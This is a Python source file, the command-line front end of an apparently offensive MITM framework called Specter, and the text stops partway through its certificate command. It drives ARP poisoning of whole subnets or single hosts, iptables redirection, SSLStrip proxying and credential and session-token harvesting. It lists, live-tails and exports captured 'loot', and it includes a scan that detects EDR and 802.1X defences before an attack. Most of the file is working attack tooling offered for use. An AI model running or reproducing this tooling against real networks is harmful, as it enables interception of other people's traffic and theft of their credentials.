#!/usr/bin/env python3
"""
specter-cli — Full command-line interface for the Specter MITM Framework.

Operates entirely from the terminal — no browser required.  Every capability
exposed by the GUI is available here, plus headless attack mode.

Usage:
    specter-cli <command> [subcommand] [options]

Commands:
    attack      Start / stop / headless the full attack stack
    engine      Manage the MITM job engine (mitmserver) process directly
    arp         ARP cache poisoning vectors
    jobs        Manage individual attack jobs in the database
    loot        View, export, watch, and clear captured credentials / tokens
    hosts       View discovered hosts
    scan        Run passive network defense intelligence scan
    ca          CA certificate management (generate / upload / delete)
    config      View / set runtime configuration values
    init        Initialise (or reset) the attack database

Key subcommands:
    attack headless -g <gw> [--arp-mode all] [--iptables sslstrip]
        One-command attack: iptables + engine + ARP poison + live loot tail.
        Ctrl+C stops cleanly and re-ARPs the network.

    jobs run <id>
        Execute a job's handler immediately without waiting for the engine poll.

    jobs stop <id>
        Send SIGTERM to a running job by its DB-recorded PID.

    loot watch [-t 10] [-i 2]
        Live tail with history: shows last N entries on start, then tails.

Run 'specter-cli <command> --help' for per-command options.

Authors: r00t0v3rr1d3 & 0sm0s1z
"""
import argparse
import csv
import datetime
import json
import logging
import os
import signal
import sqlite3
import subprocess
import sys
import time

# ── Project root on sys.path ──────────────────────────────────────────────────
_ROOT = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, _ROOT)

import config
from lib.dbmgr import dbmgr

__version__ = "1.0.0"

# ── ANSI colour helpers ───────────────────────────────────────────────────────
_USE_COLOUR = sys.stdout.isatty() and os.name != "nt"

# On Windows, reconfigure stdout/stderr to UTF-8 so Unicode symbols work in
# Windows Terminal / modern consoles.  Falls back silently for legacy cmd.exe.
if os.name == "nt":
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except (AttributeError, OSError):
        pass

# ASCII-safe null placeholder for empty table cells
_NONE = "-"

def _c(code: str, text: str) -> str:
    return f"\033[{code}m{text}\033[0m" if _USE_COLOUR else text

def red(t):    return _c("31;1", t)
def green(t):  return _c("32;1", t)
def yellow(t): return _c("33;1", t)
def cyan(t):   return _c("36;1", t)
def bold(t):   return _c("1",    t)
def dim(t):    return _c("2",    t)


# ── Pretty-print helpers ──────────────────────────────────────────────────────

def _banner():
    print(cyan(
        "\n"
        "  +---------------------------------------------------------+\n"
        "  |   S P E C T E R  --  MITM Framework CLI                |\n"
        "  +---------------------------------------------------------+\n"
    ))
    print(dim(f"  v{__version__}  |  authors: r00t0v3rr1d3 & 0sm0s1z\n"))


def _table(headers: list[str], rows: list[list], col_sep: str = "  ") -> None:
    """Print a bordered ASCII table to stdout."""
    if not rows:
        print(dim("  (no entries)"))
        return
    widths = [len(h) for h in headers]
    for row in rows:
        for i, cell in enumerate(row):
            widths[i] = max(widths[i], len(str(cell)))
    divider = "+" + "+".join("-" * (w + 2) for w in widths) + "+"
    def _row(cells):
        return "|" + "|".join(f" {str(c):<{widths[i]}} " for i, c in enumerate(cells)) + "|"
    print(divider)
    print(_row([bold(h) for h in headers]))
    print(divider)
    for row in rows:
        print(_row(row))
    print(divider)


def _ok(msg: str)   -> None: print(green("  [+] ") + msg)
def _err(msg: str)  -> None: print(red("  [!] ")   + msg, file=sys.stderr)
def _warn(msg: str) -> None: print(yellow("  [*] ") + msg)
def _info(msg: str) -> None: print(cyan("  [>] ")   + msg)


def _fmt_output(data, fmt: str) -> None:
    """Print data in the requested format (table / json / csv)."""
    if fmt == "json":
        print(json.dumps(data, indent=2))
    elif fmt == "csv":
        if not data:
            return
        writer = csv.DictWriter(sys.stdout, fieldnames=data[0].keys())
        writer.writeheader()
        writer.writerows(data)
    else:
        # table — handled by callers with _table()
        pass


# ── Database bootstrap ────────────────────────────────────────────────────────

def _init_db(reset: bool = False) -> None:
    """Create (or reset) the attack database from db_definition.sql."""
    schema_file = os.path.join(_ROOT, "lib", "db_definition.sql")
    db_path     = config.DB_PATH

    if reset and os.path.exists(db_path):
        os.remove(db_path)
        _warn(f"Deleted existing database: {db_path}")

    if not os.path.exists(schema_file):
        _err(f"Schema file not found: {schema_file}")
        sys.exit(1)

    with open(schema_file) as f:
        schema_sql = f.read()

    conn = sqlite3.connect(db_path)
    conn.executescript(schema_sql)
    conn.commit()
    conn.close()
    _ok(f"Database initialised: {db_path}")


# ── Subcommand: init ──────────────────────────────────────────────────────────

def cmd_init(args: argparse.Namespace) -> None:
    """Initialise or reset the attack database."""
    if args.reset:
        ans = input(yellow("  ! ") + "This will DELETE all loot, jobs, and hosts. Continue? [y/N] ")
        if ans.strip().lower() != "y":
            _info("Aborted.")
            return
    _init_db(reset=args.reset)
    _info(f"DB path: {config.DB_PATH}")


# ── Subcommand: engine ────────────────────────────────────────────────────────

def cmd_engine(args: argparse.Namespace) -> None:
    """Start / stop / status of the mitmserver job engine."""
    mitmserver = os.path.join(_ROOT, "mitmserver.py")

    if args.engine_action == "start":
        _info("Starting MITM engine (mitmserver.py) in background...")
        log_flag = ["--log-level", args.log_level] if hasattr(args, "log_level") else []
        proc = subprocess.Popen(
            [sys.executable, mitmserver] + log_flag,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        # Persist PID so we can stop it later
        pid_file = os.path.join(config.LOG_DIR, "mitmserver.pid")
        with open(pid_file, "w") as f:
            f.write(str(proc.pid))
        _ok(f"Engine started  PID={proc.pid}  (pid file: {pid_file})")

    elif args.engine_action == "stop":
        pid_file = os.path.join(config.LOG_DIR, "mitmserver.pid")
        if not os.path.exists(pid_file):
            _err("No PID file found - engine may not be running, or was not started via this CLI.")
            return
        with open(pid_file) as f:
            pid = int(f.read().strip())
        try:
            os.kill(pid, signal.SIGTERM)
            os.remove(pid_file)
            _ok(f"SIGTERM sent to engine PID {pid}")
        except ProcessLookupError:
            _warn(f"Process {pid} was already gone.")
            os.remove(pid_file)
        except PermissionError:
            _err(f"No permission to kill PID {pid} - try sudo.")

    elif args.engine_action == "status":
        pid_file = os.path.join(config.LOG_DIR, "mitmserver.pid")
        if os.path.exists(pid_file):
            with open(pid_file) as f:
                pid = int(f.read().strip())
            # Check if process is still alive
            try:
                os.kill(pid, 0)
                _ok(f"Engine is {green('RUNNING')}  PID={pid}")
            except (ProcessLookupError, PermissionError):
                _warn(f"PID file exists (PID={pid}) but process is not running.")
        else:
            _info(f"Engine is {red('STOPPED')} (no PID file)")

        # Show job state from DB
        try:
            jobs = dbmgr().get_jobs()
            running = [j for j in jobs if j["Enabled"] == 1]
            _info(f"{len(running)} job(s) currently marked Enabled in DB")
        except Exception as exc:
            _warn(f"Could not read DB: {exc}")


# ── Subcommand: attack ────────────────────────────────────────────────────────

def cmd_attack(args: argparse.Namespace) -> None:
    """
    High-level attack control.

    'start' — optionally configure gateway, then activate all jobs and
              launch the engine in one step.
    'stop'  — deactivate all jobs and send SIGTERM to the engine.
    'status'— print a combined job + engine status summary.
    """
    db = dbmgr()

    if args.attack_action == "start":
        # Optionally store gateway for cleanup
        if args.gateway:
            db.set_setting("gateway", args.gateway)
            _info(f"Gateway set to {args.gateway}")

        # Optionally configure iptables
        if args.iptables:
            from lib.feeds import rawPacket
            _info(f"Configuring iptables for mode: {args.iptables}")
            try:
                rawPacket().iptablesConfig(args.iptables)
                _ok("iptables configured")
            except Exception as exc:
                _err(f"iptables config failed: {exc}")
                _warn("Continuing without iptables setup - run as root for this step.")

        # Activate all jobs in DB
        jobs = db.get_jobs()
        if not jobs:
            _warn("No jobs in database. Run 'specter-cli init' or add jobs with 'specter-cli jobs add'.")
            return
        for job in jobs:
            db.set_job_active(job["ID"], True)
        _ok(f"Activated {len(jobs)} job(s)")

        # Launch engine
        mitmserver = os.path.join(_ROOT, "mitmserver.py")
        proc = subprocess.Popen(
            [sys.executable, mitmserver],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        pid_file = os.path.join(config.LOG_DIR, "mitmserver.pid")
        with open(pid_file, "w") as f:
            f.write(str(proc.pid))
        _ok(f"Engine started  PID={proc.pid}")
        print()
        _info("Attack is live. Use 'specter-cli loot watch' to monitor captured credentials.")
        _info("Use 'specter-cli attack stop' to cleanly shut down.")

    elif args.attack_action == "stop":
        # Deactivate all jobs
        jobs = db.get_jobs()
        for job in jobs:
            db.set_job_active(job["ID"], False)
        _ok(f"Deactivated {len(jobs)} job(s)")

        # Stop engine
        pid_file = os.path.join(config.LOG_DIR, "mitmserver.pid")
        if os.path.exists(pid_file):
            with open(pid_file) as f:
                pid = int(f.read().strip())
            try:
                os.kill(pid, signal.SIGTERM)
                os.remove(pid_file)
                _ok(f"Engine stopped  (PID {pid} sent SIGTERM)")
            except ProcessLookupError:
                os.remove(pid_file)
                _warn("Engine process was already gone.")
            except PermissionError:
                _err(f"Cannot kill PID {pid} - try sudo.")
        else:
            _warn("Engine PID file not found - was it started via this CLI?")

        # Re-ARP if gateway is known
        gateway = db.get_setting("gateway")
        if gateway:
            _info(f"Re-ARPing network (gateway={gateway})...")
            try:
                from lib.vectors import arpPoison
                arpPoison().rearpNetwork(gateway)
                _ok("Network restored")
            except Exception as exc:
                _warn(f"Re-ARP failed: {exc}")

    elif args.attack_action == "status":
        # Engine
        pid_file = os.path.join(config.LOG_DIR, "mitmserver.pid")
        if os.path.exists(pid_file):
            with open(pid_file) as f:
                pid = int(f.read().strip())
            try:
                os.kill(pid, 0)
                engine_status = green(f"RUNNING  PID={pid}")
            except (ProcessLookupError, PermissionError):
                engine_status = yellow(f"STALE PID={pid}")
        else:
            engine_status = red("STOPPED")

        print(f"\n  Engine : {engine_status}")

        # Jobs
        jobs = db.get_jobs()
        if not jobs:
            print(f"  Jobs   : {dim('(none)')}\n")
            return

        rows = []
        for j in jobs:
            state = green("running") if j["Enabled"] else (yellow("active") if j["Active"] else dim("idle"))
            rows.append([j["ID"], j["Name"], j["CmdKey"], j["CmdArgs"] or "", state,
                         str(j["PID"]) if j["PID"] else _NONE])
        print()
        _table(["ID", "Name", "CmdKey", "Args", "State", "PID"], rows)

        # Loot summary
        loot = db.get_loot(limit=9999)
        new  = sum(1 for l in loot if l["New"] == 1)
        print(f"\n  Loot   : {bold(str(len(loot)))} total  ({yellow(str(new))} new)\n")

    elif args.attack_action == "headless":
        """
        Headless attack mode — runs the full stack in one blocking process.

        Steps:
          1. Validate prerequisites (gateway required).
          2. Optionally configure iptables.
          3. Activate all DB jobs + start the mitmserver engine.
          4. Optionally start ARP poisoning in a subprocess.
          5. Block in a status loop printing live loot counts.
          6. On Ctrl+C: stop everything, re-ARP, restore iptables.

        This is the 'single command' equivalent of running specter in a screen
        session on Kali - no browser, no GUI, no separate terminals needed.
        """
        import threading

        gateway = args.gateway
        if not gateway:
            _err("--gateway is required for headless mode.")
            _info("Example: specter-cli attack headless --gateway 192.168.1.1")
            sys.exit(1)

        db.set_setting("gateway", gateway)

        # ── iptables ──────────────────────────────────────────────────────────
        if args.iptables:
            from lib.feeds import rawPacket
            _info(f"Configuring iptables ({args.iptables} mode)...")
            try:
                rawPacket().iptablesConfig(args.iptables)
                _ok("iptables configured")
            except Exception as exc:
                _err(f"iptables failed: {exc}")
                _warn("Continuing without iptables - run as root for this step.")

        # ── activate all jobs ─────────────────────────────────────────────────
        jobs = db.get_jobs()
        if not jobs:
            _warn("No jobs in DB. Run 'specter-cli init' or 'specter-cli jobs add' first.")
            sys.exit(1)
        for job in jobs:
            db.set_job_active(job["ID"], True)
        _ok(f"Activated {len(jobs)} DB job(s)")

        # ── start engine ──────────────────────────────────────────────────────
        mitmserver = os.path.join(_ROOT, "mitmserver.py")
        engine_proc = subprocess.Popen(
            [sys.executable, mitmserver],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
        pid_file = os.path.join(config.LOG_DIR, "mitmserver.pid")
        with open(pid_file, "w") as f:
            f.write(str(engine_proc.pid))
        _ok(f"Engine started  PID={engine_proc.pid}")

        # ── optional ARP poison ───────────────────────────────────────────────
        arp_proc = None
        if args.arp_mode:
            from lib.vectors import arpPoison
            rate = str(args.arp_rate)
            _info(f"Starting ARP poison ({args.arp_mode}) gateway={gateway} rate={rate}s...")
            try:
                if args.arp_mode == "all":
                    arp_pid = arpPoison().poisonAll(f"{gateway},{rate}")
                else:
                    if not args.arp_target:
                        _err("--arp-target is required when --arp-mode=host")
                        sys.exit(1)
                    arp_pid = arpPoison().poisonHost(f"{args.arp_target},{gateway},{rate}")
                _ok(f"ARP poison started  PID={arp_pid}")
                # We store just the pid integer; the process was spawned by arpmitm
                arp_proc = arp_pid
            except Exception as exc:
                _warn(f"ARP poison failed to start: {exc}")

        # ── status loop ───────────────────────────────────────────────────────
        print()
        _ok("Headless attack is live. Press Ctrl+C to stop cleanly.")
        print(f"  {dim('Gateway  :')} {gateway}")
        print(f"  {dim('Jobs     :')} {len(jobs)}")
        print(f"  {dim('Loot file:')} specter-cli loot watch  (in another terminal)")
        print()

        seen_loot: set = set(e["ID"] for e in db.get_loot(limit=9999))
        try:
            while True:
                time.sleep(args.status_interval)
                current = db.get_loot(limit=500)
                fresh   = [e for e in current if e["ID"] not in seen_loot]
                for e in fresh:
                    seen_loot.add(e["ID"])
                    d  = _parse_loot_details(e["Details"])
                    ts = e["Datetime"] or datetime.datetime.now().strftime("%d-%m-%Y %H:%M")
                    print(
                        f"  {cyan(ts)}  {yellow('LOOT')}  "
                        f"{yellow(d['protocol']):<8} "
                        f"{bold(d['source']):<18} "
                        f"{d['type']:<20} "
                        f"{d['value'][:60]}"
                    )
        except KeyboardInterrupt:
            print()
            _warn("Shutting down headless attack...")

            # Stop engine
            try:
                os.kill(engine_proc.pid, signal.SIGTERM)
                _ok(f"Engine stopped (PID {engine_proc.pid})")
            except Exception:
                pass
            if os.path.exists(pid_file):
                os.remove(pid_file)

            # Stop ARP poison
            if arp_proc:
                try:
                    os.kill(arp_proc, signal.SIGTERM)
                    _ok(f"ARP poison stopped (PID {arp_proc})")
                except Exception:
                    pass

            # Deactivate all jobs
            for job in db.get_jobs():
                db.set_job_active(job["ID"], False)

            # Re-ARP
            _info("Re-ARPing network...")
            try:
                from lib.vectors import arpPoison
                arpPoison().rearpNetwork(gateway)
                _ok("Network restored")
            except Exception as exc:
                _warn(f"Re-ARP failed: {exc}")

            print()
            _ok("Headless attack stopped cleanly.")


# ── Subcommand: arp ───────────────────────────────────────────────────────────

def cmd_arp(args: argparse.Namespace) -> None:
    """ARP poisoning — run directly (blocking) or register as a job."""

    from lib.vectors import arpPoison

    if args.arp_action == "poison-all":
        rate = str(args.rate)
        _info(f"Poisoning entire subnet via {bold(args.gateway)} (rate={rate}s, Ctrl+C to stop)")
        _warn("This runs in the foreground. Press Ctrl+C to stop and re-ARP.")
        # Run via vectors.py (spawns arpmitm subprocess, then we wait)
        try:
            pid = arpPoison().poisonAll(f"{args.gateway},{rate}")
            _ok(f"arpmitm started  PID={pid}")
            # Block and forward signals
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            _warn("Interrupted - sending SIGTERM to arpmitm...")
            try:
                os.kill(pid, signal.SIGTERM)
            except Exception:
                pass
            _info("Re-ARPing network...")
            try:
                arpPoison().rearpNetwork(args.gateway)
                _ok("Network restored")
            except Exception as exc:
                _err(f"Re-ARP failed: {exc}")

    elif args.arp_action == "poison-host":
        rate = str(args.rate)
        _info(f"Poisoning {bold(args.target)} via {bold(args.gateway)} (rate={rate}s)")
        _warn("Foreground - press Ctrl+C to stop.")
        try:
            pid = arpPoison().poisonHost(f"{args.target},{args.gateway},{rate}")
            _ok(f"arpmitm started  PID={pid}")
            while True:
                time.sleep(1)
        except KeyboardInterrupt:
            _warn("Interrupted.")
            try:
                os.kill(pid, signal.SIGTERM)
            except Exception:
                pass
            try:
                arpPoison().rearpNetwork(args.gateway)
                _ok("Network restored")
            except Exception as exc:
                _err(f"Re-ARP failed: {exc}")

    elif args.arp_action == "rearp":
        _info(f"Re-ARPing network (gateway={bold(args.gateway)})...")
        try:
            arpPoison().rearpNetwork(args.gateway)
            _ok("Re-ARP complete - victim caches restored.")
        except Exception as exc:
            _err(f"Re-ARP failed: {exc}")

    elif args.arp_action == "scan":
        _info(f"Scanning subnet of {bold(args.gateway)} for live hosts...")
        from packages.arpmitm.arpmitm import _discover_subnet
        hosts = _discover_subnet(args.gateway)
        if hosts:
            _table(["#", "IP Address"], [[i + 1, h] for i, h in enumerate(hosts)])
            _ok(f"{len(hosts)} host(s) found")
        else:
            _warn("No hosts discovered (requires root / CAP_NET_RAW).")


# ── Subcommand: jobs ──────────────────────────────────────────────────────────

# Human-readable names for all built-in CmdKeys
_JOB_PRESETS = {
    "http-proxy":       ("HTTP Port Proxy",             "rawPacket.portProxy",         "80,10000",                       "feed"),
    "sslstrip":         ("SSLStrip / mitmproxy",         "sslstrip.proxy",              "10000",                          "feed"),
    "mitmweb":          ("mitmproxy Interactive UI",     "mitmproxyInteractive.start",  "8081",                           "feed"),
    "http-harvest":     ("HTTP Credential Harvester",    "harvester.httpHarvester",     "packages/sslstrip.log",          "consumer"),
    "token-harvest":    ("Session Token Harvester",      "harvester.tokenHarvester",    "10001",                          "consumer"),
    "arp-all":          ("ARP Poison - Entire Subnet",   "arpPoison.poisonAll",         "10.0.0.1,15",                    "vector"),
    "arp-host":         ("ARP Poison - Single Host",     "arpPoison.poisonHost",        "192.168.1.50,10.0.0.1,15",       "vector"),
    "arp-restore":      ("ARP Restore / Re-ARP",         "arpPoison.rearpNetwork",      "10.0.0.1",                       "vector"),
}

def cmd_jobs(args: argparse.Namespace) -> None:
    db = dbmgr()

    if args.jobs_action == "list":
        jobs = db.get_jobs()
        if args.format in ("json", "csv"):
            _fmt_output(jobs, args.format)
            return
        if not jobs:
            _warn("No jobs configured. Run 'specter-cli init' or 'specter-cli jobs add'.")
            return
        rows = []
        for j in jobs:
            state = green("RUN") if j["Enabled"] else (yellow("ACT") if j["Active"] else dim("---"))
            rows.append([
                j["ID"],
                j["Name"][:32],
                j["CmdKey"],
                (j["CmdArgs"] or "")[:28],
                j["Type"] or _NONE,
                state,
                str(j["PID"]) if j["PID"] else _NONE,
            ])
        print()
        _table(["ID", "Name", "CmdKey", "Args", "Type", "St", "PID"], rows)
        print(f"\n  {dim('St legend:')}  {green('RUN')}=running  {yellow('ACT')}=active/pending  {dim('---')}=idle\n")

    elif args.jobs_action == "add":
        if args.preset:
            if args.preset not in _JOB_PRESETS:
                _err(f"Unknown preset '{args.preset}'. Available: {', '.join(_JOB_PRESETS)}")
                sys.exit(1)
            name, cmd_key, cmd_args, job_type = _JOB_PRESETS[args.preset]
            # Allow arg override
            if args.args:
                cmd_args = args.args
            if args.name:
                name = args.name
        elif args.key and args.args is not None:
            name     = args.name or args.key
            cmd_key  = args.key
            cmd_args = args.args
            job_type = args.type or ""
        else:
            _err("Provide --preset NAME or both --key CMDKEY and --args CMDARGS.")
            sys.exit(1)

        jid = db.create_job(name, cmd_key, cmd_args, job_type)
        _ok(f"Job #{jid} created: [{cmd_key}] {name}  args='{cmd_args}'")

    elif args.jobs_action == "activate":
        job = db.get_job(args.id)
        if not job:
            _err(f"Job #{args.id} not found.")
            sys.exit(1)
        db.set_job_active(args.id, True)
        _ok(f"Job #{args.id} '{job['Name']}' -> Active=1  (engine will start it on next poll)")

    elif args.jobs_action == "deactivate":
        job = db.get_job(args.id)
        if not job:
            _err(f"Job #{args.id} not found.")
            sys.exit(1)
        db.set_job_active(args.id, False)
        _ok(f"Job #{args.id} '{job['Name']}' -> Active=0  (engine will stop it on next poll)")

    elif args.jobs_action == "delete":
        job = db.get_job(args.id)
        if not job:
            _err(f"Job #{args.id} not found.")
            sys.exit(1)
        if not args.yes:
            ans = input(yellow("  ! ") + f"Delete job #{args.id} '{job['Name']}'? [y/N] ")
            if ans.strip().lower() != "y":
                _info("Aborted.")
                return
        db.delete_job(args.id)
        _ok(f"Job #{args.id} deleted.")

    elif args.jobs_action == "presets":
        rows = [[k, v[0], v[1], v[2], v[3]] for k, v in _JOB_PRESETS.items()]
        print()
        _table(["Preset", "Description", "CmdKey", "Default Args", "Type"], rows)
        print()
        _info("Usage: specter-cli jobs add --preset <name> [--args OVERRIDE] [--name LABEL]")
        print()

    elif args.jobs_action == "run":
        """
        Directly invoke a job's handler right now, without waiting for
        mitmserver's poll cycle.  The job's PID is recorded in the DB
        and it is marked Enabled so the engine knows it is running.
        Useful for one-shot operations or when mitmserver isn't running.
        """
        job = db.get_job(args.id)
        if not job:
            _err(f"Job #{args.id} not found.")
            sys.exit(1)

        # Import the dispatch table from mitmserver without starting the engine
        import importlib.util as _ilu
        ms_path = os.path.join(_ROOT, "mitmserver.py")
        spec    = _ilu.spec_from_file_location("_ms", ms_path)
        ms      = _ilu.module_from_spec(spec)
        spec.loader.exec_module(ms)

        cmd_key  = job["CmdKey"]
        cmd_args = job["CmdArgs"] or ""

        handler = ms.JOB_DISPATCH.get(cmd_key)
        if handler is None:
            _err(f"Unknown CmdKey '{cmd_key}' - not in JOB_DISPATCH.")
            _info(f"Valid keys: {', '.join(ms.JOB_DISPATCH.keys())}")
            sys.exit(1)

        _info(f"Running job #{job['ID']} '{job['Name']}' [{cmd_key}] args='{cmd_args}'")
        try:
            pid = handler(cmd_args)
            db.set_job_enabled(job["ID"], True, pid=pid)
            db.set_job_active(job["ID"], True)
            _ok(f"Job started  PID={pid}")
            _info("Job is now running. Use 'specter-cli jobs list' to check status.")
            _info("Use 'specter-cli jobs stop <id>' or 'specter-cli attack stop' to terminate.")
        except Exception as exc:
            _err(f"Job failed to start: {exc}")
            sys.exit(1)

    elif args.jobs_action == "stop":
        """Send SIGTERM to a running job by its DB-recorded PID."""
        job = db.get_job(args.id)
        if not job:
            _err(f"Job #{args.id} not found.")
            sys.exit(1)
        pid = job.get("PID")
        if not pid:
            _warn(f"Job #{args.id} '{job['Name']}' has no recorded PID (may not be running).")
            db.set_job_enabled(job["ID"], False)
            db.set_job_active(job["ID"], False)
            return
        try:
            os.kill(pid, signal.SIGTERM)
            _ok(f"SIGTERM sent to job #{args.id} '{job['Name']}' PID={pid}")
        except ProcessLookupError:
            _warn(f"PID {pid} was already gone.")
        except PermissionError:
            _err(f"No permission to kill PID {pid} - try sudo.")
        db.set_job_enabled(job["ID"], False)
        db.set_job_active(job["ID"], False)
        _ok(f"Job #{args.id} marked stopped.")


# ── Subcommand: loot ──────────────────────────────────────────────────────────

def _parse_loot_details(raw: str) -> dict:
    """Parse the #source#protocol#type#value loot format."""
    parts = (raw or "").split("#")
    parts = [p for p in parts if p]
    return {
        "source":   parts[0] if len(parts) > 0 else _NONE,
        "protocol": parts[1] if len(parts) > 1 else _NONE,
        "type":     parts[2] if len(parts) > 2 else _NONE,
        "value":    parts[3] if len(parts) > 3 else _NONE,
    }


def cmd_loot(args: argparse.Namespace) -> None:
    db = dbmgr()

    if args.loot_action == "list":
        entries = db.get_loot(limit=args.limit)

        if args.new_only:
            entries = [e for e in entries if e["New"] == 1]

        if args.type:
            entries = [e for e in entries
                       if args.type.lower() in (e.get("Details") or "").lower()]

        if args.format == "json":
            print(json.dumps(entries, indent=2))
            return
        if args.format == "csv":
            if entries:
                parsed = []
                for e in entries:
                    d = _parse_loot_details(e["Details"])
                    parsed.append({
                        "ID": e["ID"], "Datetime": e["Datetime"],
                        "New": e["New"], **d,
                    })
                writer = csv.DictWriter(sys.stdout,
                                        fieldnames=["ID","Datetime","New","source","protocol","type","value"])
                writer.writeheader()
                writer.writerows(parsed)
            return

        # Table
        if not entries:
            _warn("No loot captured yet.")
            return
        rows = []
        for e in entries:
            d = _parse_loot_details(e["Details"])
            new_flag = yellow("NEW") if e["New"] == 1 else dim("   ")
            rows.append([
                e["ID"],
                new_flag,
                e["Datetime"] or _NONE,
                d["source"],
                d["protocol"],
                d["type"],
                d["value"][:60],
            ])
        print()
        _table(["ID", " ", "Datetime", "Source", "Proto", "Type", "Value"], rows)
        new_count = sum(1 for e in entries if e["New"] == 1)
        print(f"\n  {len(entries)} entr{'y' if len(entries)==1 else 'ies'}  ({yellow(str(new_count))} new)\n")

    elif args.loot_action == "export":
        entries = db.get_loot(limit=10000)
        out_path = args.output or f"specter-loot-{int(time.time())}.csv"
        with open(out_path, "w", newline="") as f:
            writer = csv.DictWriter(f, fieldnames=["ID","Datetime","New","source","protocol","type","value"])
            writer.writeheader()
            for e in entries:
                d = _parse_loot_details(e["Details"])
                writer.writerow({"ID": e["ID"], "Datetime": e["Datetime"], "New": e["New"], **d})
        _ok(f"Exported {len(entries)} entries to {out_path}")

    elif args.loot_action == "clear":
        entries = db.get_loot(limit=9999)
        if not entries:
            _warn("Loot table is already empty.")
            return
        if not args.yes:
            ans = input(yellow("  ! ") + f"Delete all {len(entries)} loot entries? [y/N] ")
            if ans.strip().lower() != "y":
                _info("Aborted.")
                return
        with sqlite3.connect(config.DB_PATH) as conn:
            conn.execute("DELETE FROM Loot")
        _ok(f"Cleared {len(entries)} loot entries.")

    elif args.loot_action == "watch":
        _info(f"Watching for new loot (Ctrl+C to stop)...")

        # Show the last N existing entries first so the operator sees context
        tail_n = getattr(args, "tail", 10)
        existing = db.get_loot(limit=9999)
        to_show  = existing[:tail_n] if existing else []
        seen     = set(e["ID"] for e in existing)

        if to_show:
            print(f"\n  {dim(f'-- last {len(to_show)} existing entries --')}")
            for e in reversed(to_show):
                d  = _parse_loot_details(e["Details"])
                ts = e["Datetime"] or "-"
                flag = yellow(" NEW") if e["New"] == 1 else "    "
                print(
                    f"  {dim(ts)}  {flag}  "
                    f"{yellow(d['protocol']):<8} "
                    f"{bold(d['source']):<18} "
                    f"{d['type']:<20} "
                    f"{d['value'][:70]}"
                )
            print(f"  {dim('-- live tail --')}\n")
        else:
            print(f"  {dim('(no existing entries - waiting for new loot...)')}\n")

        try:
            while True:
                time.sleep(args.interval)
                current = db.get_loot(limit=500)
                fresh   = [e for e in current if e["ID"] not in seen]
                for e in fresh:
                    seen.add(e["ID"])
                    d  = _parse_loot_details(e["Details"])
                    ts = e["Datetime"] or datetime.datetime.now().strftime("%d-%m-%Y %H:%M")
                    print(
                        f"  {cyan(ts)}  {yellow('NEW ')}  "
                        f"{yellow(d['protocol']):<8} "
                        f"{bold(d['source']):<18} "
                        f"{d['type']:<20} "
                        f"{d['value'][:70]}"
                    )
        except KeyboardInterrupt:
            print()
            _info("Watch stopped.")

    elif args.loot_action == "seen":
        db.mark_loot_seen(args.id)
        _ok(f"Loot entry #{args.id} marked as seen.")


# ── Subcommand: hosts ─────────────────────────────────────────────────────────

def cmd_hosts(args: argparse.Namespace) -> None:
    db    = dbmgr()
    hosts = db.get_hosts()

    if args.format == "json":
        print(json.dumps(hosts, indent=2))
        return
    if args.format == "csv":
        if hosts:
            writer = csv.DictWriter(sys.stdout, fieldnames=hosts[0].keys())
            writer.writeheader()
            writer.writerows(hosts)
        return

    if not hosts:
        _warn("No hosts discovered yet. Start an attack first.")
        return

    # Annotate with loot counts
    loot = db.get_loot(limit=9999)
    counts: dict[int, int] = {}
    for l in loot:
        counts[l["HID"]] = counts.get(l["HID"], 0) + 1

    rows = []
    for h in hosts:
        n = counts.get(h["ID"], 0)
        loot_cell = yellow(str(n)) if n > 0 else dim("0")
        rows.append([h["ID"], h["Host"], h["OS"] or "Unknown", h["LastActive"] or _NONE, loot_cell])
    print()
    _table(["ID", "IP Address", "OS", "Last Active", "Loot"], rows)
    print()


# ── Subcommand: scan ──────────────────────────────────────────────────────────

_RISK_COLOUR = {"high": red, "medium": yellow, "low": green, "unknown": dim}

def cmd_scan(args: argparse.Namespace) -> None:
    """Passive network defense intelligence scan."""
    from lib.netintel import scan

    _info(f"Starting passive scan ({args.duration}s)... requires root / CAP_NET_RAW\n")
    result = scan(duration=args.duration, force=True)

    if args.format == "json":
        print(json.dumps(result, indent=2))
        return

    # Indicator table
    indicators = [
        ("802.1X / NAC",    result["dot1x"]),
        ("ARP Monitoring",  result["arp_monitor"]),
        ("Managed Switch",  result["managed_switch"]),
        ("EDR / Endpoint",  result["edr"]),
        ("QUIC / HTTP3",    result["quic"]),
    ]
    rows = []
    for name, ind in indicators:
        risk   = ind.get("risk", "unknown")
        colour = _RISK_COLOUR.get(risk, dim)
        rows.append([name, colour(risk.upper()), ind.get("label", _NONE)])
    print()
    _table(["Indicator", "Risk", "Detail"], rows)

    # Meta
    meta = result.get("meta", {})
    if meta.get("error"):
        _err(f"Scan error: {meta['error']}")
    else:
        print(f"\n  Interface: {meta.get('interface','?')}  "
              f"Duration: {meta.get('sniff_duration','?')}s  "
              f"Elapsed: {meta.get('sniff_time','?')}s\n")

    # Overall risk + guidance
    highs   = sum(1 for _, i in indicators if i.get("risk") == "high")
    mediums = sum(1 for _, i in indicators if i.get("risk") == "medium")
    if highs >= 2:
        overall = red("HIGH")
    elif highs == 1 or mediums >= 2:
        overall = yellow("MEDIUM")
    else:
        overall = green("LOW")
    print(f"  Overall risk: {overall}\n")

    # EDR hints
    if result["edr"]["detected"]:
        hints = result["edr"].get("hints", [])
        _warn(f"EDR beacons detected: {', '.join(hints[:5])}")
    if result["dot1x"]["detected"]:
        _warn("802.1X active - ARP poisoning may be blocked on this segment.")


# ── Subcommand: ca ────────────────────────────────────────────────────────────

def cmd_ca(args: argparse.Namespace) -> None:
    """CA certificate management (generate / status / delete)."""
    db = dbmgr()

    if args.ca_action == "status":
        cert_path = db.get_setting("ca_cert_path") or config.MITM_CA_CERT
        key_path  = db.get_setting("ca_key_path")  or config.MITM_CA_KEY
        if cert_path and os.path.exists(cert_path) and key_path and os.path.exists(key_path):
            _ok(f"CA certificate is {green('CONFIGURED')}")
            _info(f"Cert : {cert_path}")
            _info(f"Key  : {key_path}")
        else:
            _warn("No CA certificate configured.")
